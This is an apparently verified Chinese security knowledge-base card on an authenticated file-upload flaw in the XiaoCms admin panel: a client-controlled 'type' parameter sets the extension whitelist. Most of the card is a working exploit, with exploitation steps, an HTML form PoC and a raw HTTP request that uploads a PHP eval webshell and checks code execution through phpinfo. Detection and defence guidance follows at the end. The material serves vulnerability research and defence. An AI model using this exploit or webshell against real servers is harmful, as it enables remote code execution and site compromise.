---
id: web-generic-file-upload-xiaocms-uploadify-upload-type-param-php
title: XiaoCms uploadfile uploadify_upload 的 GET type 参数直接作为 set_limit_type 白名单：type=php 上传 .php WebShell 到 /data/upload/file/
type: scenario
domain: web
path: web/generic/file-upload
technique: xiaocms-uploadify-upload-type-param-whitelist-php
tags:
- php
- cms
- xiaocms
- file-upload
- webshell
- allowlist-bypass
- request-parameter
- cve-2018
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:37:11+08:00'
  notes: 已对照原文与17张截图核对：uploadify_uploadAction 从 GET type 取白名单(explode->set_limit_type->in_array)，request 需 submit 字段、文件字段 file，落盘 /data/upload/file/YYYYMM/md5(time()).原名.php，图15 Key 列与源码字段不一致已在卡中注明；kindeditor 分支白名单写死；与通用 allow 参数卡为不同 CMS 实例；未本机复跑。
url: /docs/web/generic/file-upload/web-generic-file-upload-xiaocms-uploadify-upload-type-param-php/
draft: false
kb_aliases:
- XiaoCms 任意文件上传
- XiaoCms uploadify_upload type=php
- XiaoCms uploadfile.php 上传
- uploadify_upload 扩展名白名单参数可控
- limit_type 参数可控上传 php
---

## 一句话结论

XiaoCms 后台 `admin/index.php?c=uploadfile&a=uploadify_upload` 动作从 GET 参数 `type` 取上传类型白名单，经 `explode(',', $type)` 传给上传类的 `set_limit_type()`，`parse_init()` 再用 `in_array(get_file_ext(), $this->limit_type)` 校验扩展名；请求带上 `type=php&size=1000` 并把文件字段名取 `file` 提交 `1.php`，校验即变成「只允许 php」，文件被 `move_uploaded_file` 落到 `/data/upload/file/<年月>/<md5(time())>1.php` 并回显路径，访问即执行（原文成功跑出 phpinfo 页面）。同文件里 `kindeditor_uploadAction` 的扩展名数组是写死的，不能走同样路子。

## 原理

- **控制器**：`uploadfile` 控制器的 `uploadify_uploadAction()`：
  ```php
  $type = $this->get('type');
  $size = (int)$this->get('size');
  if ($this->post('submit')) {
      $data = $this->upload('file', explode(',', $type), $size);
      if ($data['result']) echo $data['path'];
  }
  ```
  `$type` 完全来自 GET；`$size` 只是 `limit_size = 1024*1024*size` 的上限（原文用 1000）。
- **upload 方法**：`$upload = xiaocms::load_class('upload');` 取上传类；`$ext = strtolower(substr(strrchr($_FILES[$fields]['name'], '.'), 1))` 取原始文件名最后一段后缀；扩展名属于 `jpg,jpeg,bmp,png,gif` 走 `image` 目录，否则走 `file` 目录；文件名 `md5(time()).原始文件名.'.'.$ext`，路径 `$this->dir.$dir.'/'.date('Ym').'/'`（在 `XIAOCMS_PATH` 下，即 `/data/upload/file/年月/`）；最后 `$upload->set_limit_size(1024*1024*$size)->set_limit_type($type)->upload($_FILES[$fields], XIAOCMS_PATH.$filepath)`。
- **upload 类校验**：`parse_init($file)` 里 `if ($this->limit_type) { if (!in_array($this->get_file_ext(), $this->limit_type)) { echo '您上传的:...文件格式不正确!'; exit(); } }` —— 白名单由攻击者给的 `type` 决定；`get_file_ext()` 取上传文件后缀；`upload()` 校验通过后直接 `move_uploaded_file()`。
- **为什么能传 php**：`type=php` → `explode(',', 'php') = ['php']` → 白名单只剩 php → `1.php` 的 `get_file_ext()` 返回 `php` 命中数组，通过校验并落盘为 `.php`；服务器默认解析该目录，访问即执行。
- **为什么 kindeditor 分支不行**：`kindeditor_uploadAction()` 的 `$ext_arr` 按 `dir` 写死（image/flash/media/file 各数组，不含 php），`dir` 也只能取这几个键 → 无法用参数改白名单。

## 触发条件

- 目标为 XiaoCms 且 `admin/controller/uploadfile.php` 的 `uploadify_uploadAction` 与 `upload` 类逻辑一致（原文为 XiaoCms 20141229 系列代码）。
- 需要后台管理员会话（`admin/index.php`）；可配合弱口令/CSRF/会话固定。
- `/data/upload/file/` 位于 Web 根且 PHP 能解析该目录；目录可写。
- 请求需带 `submit` 参数（`$this->post('submit')` 才进入上传分支）、`type=php`，可选 `size`。

## 利用步骤

1. 登录后台拿管理员 Cookie。
2. 构造 multipart 表单 POST 到：
   `http://<host>/admin/index.php?c=uploadfile&a=uploadify_upload&type=php&size=1000`
   文件字段名 `file`，文件名为 `1.php`，内容 `<?php @eval($_POST['c']); ?>`（或原文观察到的以 `c` 为参数的马）；同时带 `submit=submit`。
3. 响应体直接返回上传后的相对路径，如 `/data/upload/file/201811/922caf8e05098880aec9bd958f596d50.php`。
4. 访问该路径并 POST `c=phpinfo();` 验证代码执行（原文得到 PHP Version 5.6.38 的 phpinfo 页）。
5. 换 `type` 为其它后缀可上传其他文件类型；`size` 控制 `1024*1024*size` 的大小上限。

## PoC

方式一：HTML 表单（原文）

```html
<html>
  <body>
    <form action="http://127.0.0.1:8080/admin/index.php?c=uploadfile&a=uploadify_upload&type=php&size=1000"
          method="post" enctype="multipart/form-data">
      <input type="file" name="file" />
      <input type="submit" name="submit" value="submit" />
    </form>
  </body>
</html>
```

方式二：Burp Repeater（原文截图）

```http
POST /admin/index.php?c=uploadfile&a=uploadify_upload&type=php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=...
Cookie: <admin session>

--...
Content-Disposition: form-data; name="file"; filename="1.php"
Content-Type: application/octet-stream

<?php @eval($_POST['c']); ?>
--...
```

响应：`/data/upload/file/201811/922caf8e05098880aec9bd958f596d50.php`

访问：POST `c=phpinfo();` → 返回 phpinfo（PHP 5.6.38）。

说明：原文指出公开 CVE 给的 payload 不对；要点是 GET 里必须带 `type=php`（以及 `size`），文件表单字段按源码为 `file`（`$this->upload('file', ...)` → `$_FILES['file']`），且要带 `submit` 字段才进入上传分支（原文 Burp 截图里该文件项的 Key 列显示为文件名 `1.php`，与源码字段名不一致，以源码 `file` 为准）。

## 变体与关联

- 变体：`type` 可传逗号分隔多个后缀（`explode(',', $type)`），如 `type=php,phtml`；`size` 传大值放宽 `set_limit_size`。
- 关联：同类「请求参数当扩展名白名单」的通用手法见 [[web-generic-file-upload-upload-allow-param-whitelist-bypass]]；本卡是 XiaoCms 的 `type` 参数（`set_limit_type`）实例。
- 同批 XiaoCms 问题：`database&a=import` 的 `paths[]` 目录穿越任意目录删除；后台无 CSRF 校验（可 CSRF 加文章/改管理员密码）。
- 边界：需后台会话；若服务端对 `/data/upload/` 禁解析或 `type` 为空（`limit_type` 为空则 `parse_init` 跳过校验——原文 `if ($this->limit_type)` 为假时反而不查扩展名）等行为取决于版本。

## 检测与防御

- 防御：上传白名单在服务端写死，不能来自请求参数；`set_limit_type` 只接受配置常量；上传目录禁止脚本执行（`php_admin_flag engine off` / web 服务器规则）；文件重命名去掉原后缀或改为白名单后缀。
- 检测：`admin/index.php?c=uploadfile` 的 GET 中 `type` 含 `php`/`phtml` 等脚本后缀；`/data/upload/` 下出现 `.php` 文件；对上传目录的 PHP 执行日志。
- 响应：隔离或删除上传的 webshell，排查管理员会话是否被 CSRF/弱口令利用。
